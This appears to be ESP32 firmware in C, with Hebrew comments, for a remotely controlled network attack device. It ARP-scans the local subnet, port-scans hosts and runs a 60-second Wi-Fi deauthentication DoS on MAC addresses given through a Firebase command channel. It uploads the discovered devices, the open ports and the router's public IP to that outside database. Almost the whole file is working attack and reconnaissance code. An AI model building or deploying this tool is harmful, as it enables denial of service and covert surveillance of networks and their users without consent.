#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_system.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_log.h"
#include "nvs_flash.h"
#include "cJSON.h"
#include "lwip/etharp.h"
#include "lwip/ip4_addr.h"
#include "lwip/inet.h"
#include "lwip/sockets.h"
#include "tcpip_adapter.h"
#include "driver/gpio.h"
#include "driver/i2c.h"

#include "wifi_connect.h"
#include "firebase_client.h"
#include "public_ip.h"
#include "u8g2.h"
#include "u8g2_esp32_hal.h"
#include "attack.h" 

static const char *TAG = "Network_Scanner";

#define I2C_MASTER_SCL_IO 22
#define I2C_MASTER_SDA_IO 21
#define I2C_MASTER_NUM    I2C_NUM_0
#define I2C_MASTER_FREQ_HZ 400000

u8g2_t u8g2;

char last_command_ip[20] = "NONE";
char last_attack_mac[20] = "NONE";

void i2c_master_init(void) {
    i2c_config_t conf = {
        .mode = I2C_MODE_MASTER,
        .sda_io_num = I2C_MASTER_SDA_IO,
        .scl_io_num = I2C_MASTER_SCL_IO,
        .sda_pullup_en = GPIO_PULLUP_ENABLE,
        .scl_pullup_en = GPIO_PULLUP_ENABLE,
        .master.clk_speed = I2C_MASTER_FREQ_HZ,
    };
    i2c_param_config(I2C_MASTER_NUM, &conf);
    i2c_driver_install(I2C_MASTER_NUM, conf.mode, 0, 0, 0);
}

void update_display(const char *line1, const char *line2) {
    u8g2_ClearBuffer(&u8g2);
    u8g2_SetFont(&u8g2, u8g2_font_6x10_tf);
    u8g2_DrawStr(&u8g2, 2, 15, line1);
    if(line2) u8g2_DrawStr(&u8g2, 2, 35, line2);
    u8g2_SendBuffer(&u8g2);
}

void parse_mac_string(const char *str, uint8_t *mac) {
    unsigned int temp[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", 
               &temp[0], &temp[1], &temp[2], &temp[3], &temp[4], &temp[5]) == 6) {
        for (int i = 0; i < 6; i++) mac[i] = (uint8_t)temp[i];
    }
}

// --- פונקציית ההתקפה ---
void perform_deauth_attack(const char *target_mac_str) {
    ESP_LOGW(TAG, "!!! PREPARING BOMB ATTACK ON: %s !!!", target_mac_str);
    update_display("ATTACKING:", target_mac_str);

    wifi_ap_record_t ap_info;
    if (esp_wifi_sta_get_ap_info(&ap_info) != ESP_OK) {
        ESP_LOGE(TAG, "Failed to get AP info - Cannot Attack");
        return;
    }

    attack_target_t target;
    parse_mac_string(target_mac_str, target.target_mac);
    memcpy(target.ap_mac, ap_info.bssid, 6);
    target.channel = ap_info.primary;

    // ביצוע התקפה ל-60 שניות
    attack_dos_start(&target, 60);

    // המתנה ל-IP כדי למנוע קריסה
    ESP_LOGI(TAG, "Waiting for network stability...");
    tcpip_adapter_ip_info_t ip_info;
    int retry_ip = 0;
    while (retry_ip < 20) {
        if (tcpip_adapter_get_ip_info(TCPIP_ADAPTER_IF_STA, &ip_info) == ESP_OK && ip_info.ip.addr != 0) {
            ESP_LOGI(TAG, "IP obtained: " IPSTR, IP2STR(&ip_info.ip));
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(1000));
        retry_ip++;
    }
    vTaskDelay(pdMS_TO_TICKS(2000));

    ESP_LOGI(TAG, "Updating Firebase...");
    firebase_set_data("commands/attack_target", "NONE"); 
    
    update_display("Attack Finished", "Scan Resuming...");
}

// --- סריקת פורטים מוגנת (עם Timeout) ---
void perform_targeted_port_scan(const char *target_ip) {
    ESP_LOGI(TAG, "Scanning Ports on %s", target_ip);
    update_display("Port Scanning:", target_ip);
    
    // הגדרת זמן מקסימלי לסריקה כולה (60 שניות)
    TickType_t start_time = xTaskGetTickCount();
    const TickType_t max_scan_time = pdMS_TO_TICKS(60000);

    firebase_set_data("scan_results/last_scan", "{\"status\":\"Scanning...\"}");

    int ports[] = {21, 22, 80, 443, 445, 3389, 8080};
    int num_ports = sizeof(ports) / sizeof(ports[0]);
    
    cJSON *res = cJSON_CreateObject();
    cJSON_AddStringToObject(res, "ip", target_ip);
    cJSON_AddStringToObject(res, "status", "Completed");

    for (int i = 0; i < num_ports; i++) {
        // בדיקה שלא עברנו את הזמן המוקצב
        if ((xTaskGetTickCount() - start_time) > max_scan_time) {
            ESP_LOGW(TAG, "Scan Timed Out!");
            break;
        }

        struct sockaddr_in dest_addr;
        dest_addr.sin_family = AF_INET;
        dest_addr.sin_port = htons(ports[i]);
        dest_addr.sin_addr.s_addr = inet_addr(target_ip);

        int sock = socket(AF_INET, SOCK_STREAM, IPPROTO_IP);
        if (sock < 0) continue;
        
        // Timeout לכל פורט בנפרד (2 שניות)
        struct timeval tv;
        tv.tv_sec = 2;
        tv.tv_usec = 0;
        setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));

        char key[10]; sprintf(key, "p%d", ports[i]);
        
        if (connect(sock, (struct sockaddr *)&dest_addr, sizeof(dest_addr)) == 0) {
            cJSON_AddStringToObject(res, key, "OPEN");
        } else {
            cJSON_AddStringToObject(res, key, "CLOSED");
        }
        close(sock);
        vTaskDelay(pdMS_TO_TICKS(50)); // שחרור קטן למעבד
    }
    
    char *json = cJSON_PrintUnformatted(res);
    firebase_set_data("scan_results/last_scan", json);
    free(json); cJSON_Delete(res);
    
    firebase_set_data("commands/scan_target", "NONE");
}

void check_for_remote_commands() {
    // בדיקה שיש אינטרנט לפני שבודקים פקודות
    tcpip_adapter_ip_info_t ip_info;
    if (tcpip_adapter_get_ip_info(TCPIP_ADAPTER_IF_STA, &ip_info) != ESP_OK || ip_info.ip.addr == 0) {
        return; 
    }

    char *cmd_ip = firebase_get_data("commands/scan_target");
    if (cmd_ip) {
        if (strcmp(cmd_ip, "NONE") != 0 && strlen(cmd_ip) > 6) {
            if (strcmp(cmd_ip, last_command_ip) != 0) {
                strncpy(last_command_ip, cmd_ip, 19);
                perform_targeted_port_scan(cmd_ip);
            }
        }
        free(cmd_ip);
    }

    char *cmd_mac = firebase_get_data("commands/attack_target");
    if (cmd_mac) {
        if (strcmp(cmd_mac, "NONE") != 0 && strlen(cmd_mac) > 10) {
             if (strcmp(cmd_mac, last_attack_mac) != 0) {
                strncpy(last_attack_mac, cmd_mac, 19);
                perform_deauth_attack(cmd_mac);
             }
        }
        free(cmd_mac);
    }
}

// --- ARP Scan ---
// --- ARP Scan ---
void send_arp_full_scan(char * from_ip) {
    void * netif = NULL; tcpip_adapter_get_netif(0, &netif);
    struct netif *netif_interface = (struct netif *)netif;
    
    update_display("Status: Scanning", "Sending ARP...");
    
    for (int i = 1; i < 255; i++) {
        if (i % 30 == 0) { // הפחתת תדירות הבדיקה כדי לא להעמיס
            check_for_remote_commands(); 
            // עדכון תצוגה קטן כדי לראות התקדמות - הוגדל ל-32
            char buf[32]; sprintf(buf, "Scanning .%d", i);
            update_display("Scanning...", buf);
        }

        char test[32]; sprintf(test, "%s%d", from_ip, i);
        ip_addr_t test_ip; ipaddr_aton(test, &test_ip);
        etharp_request(netif_interface, (ip4_addr_t*)&test_ip);
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    
    vTaskDelay(pdMS_TO_TICKS(500)); 

    for (int i = 1; i < 255; i++) {
        char test[32]; sprintf(test, "%s%d", from_ip, i);
        ip_addr_t test_ip; ipaddr_aton(test, &test_ip);
        ip4_addr_t *ipaddr_ret = NULL; 
        struct eth_addr *eth_ret = NULL;
        
        if (etharp_find_addr(NULL, (ip4_addr_t*)&test_ip, &eth_ret, (const ip4_addr_t**)&ipaddr_ret) >= 0) {
            char mac[20];
            sprintf(mac, "%02X:%02X:%02X:%02X:%02X:%02X",
                    eth_ret->addr[0], eth_ret->addr[1], eth_ret->addr[2],
                    eth_ret->addr[3], eth_ret->addr[4], eth_ret->addr[5]);
            
            // שליחה לפיירבייס
            firebase_send_device(ipaddr_ntoa(&test_ip), mac, "");
            
            ESP_LOGI(TAG, "Found: IP=%s MAC=%s", test, mac);
            update_display("Found Device:", test);
            vTaskDelay(pdMS_TO_TICKS(50));
        }
    }
}
static void scanner_task(void *pvParameters) {
    char ip_prefix[16] = "192.168.1.";
    tcpip_adapter_ip_info_t ip_info;
    vTaskDelay(pdMS_TO_TICKS(4000));

    if (tcpip_adapter_get_ip_info(0, &ip_info) == ESP_OK) {
        char *s = ip4addr_ntoa(&ip_info.ip);
        char *dot = strrchr(s, '.');
        if (dot) { strncpy(ip_prefix, s, dot - s + 1); ip_prefix[dot - s + 1] = 0; }
    }

    int count = 0;
    while (1) {
        check_for_remote_commands();
        if (count++ > 5) {
             char *pub = (char*)fetch_public_ip();
             if(pub) {
                 firebase_set_router_ip(pub);
                 update_display("Router IP:", pub);
                 vTaskDelay(pdMS_TO_TICKS(2000));
             }
             count = 0;
        }
        send_arp_full_scan(ip_prefix);
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
}

void app_main() {
    esp_err_t ret = nvs_flash_init();
    if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        ESP_ERROR_CHECK(nvs_flash_erase());
        ret = nvs_flash_init();
    }
    ESP_ERROR_CHECK(ret);
    
    i2c_master_init();
    u8g2_esp32_hal_t u8g2_hal = { .sda_pin = I2C_MASTER_SDA_IO, .scl_pin = I2C_MASTER_SCL_IO };
    u8g2_esp32_hal_init(u8g2_hal);
    u8g2_Setup_sh1106_i2c_128x64_noname_f(&u8g2, U8G2_R0, u8g2_esp32_i2c_byte_cb, u8g2_esp32_gpio_and_delay_cb);
    u8g2_InitDisplay(&u8g2);
    u8g2_SetPowerSave(&u8g2, 0);

    wifi_init_sta();
    xTaskCreate(scanner_task, "scan", 16384, NULL, 5, NULL);
}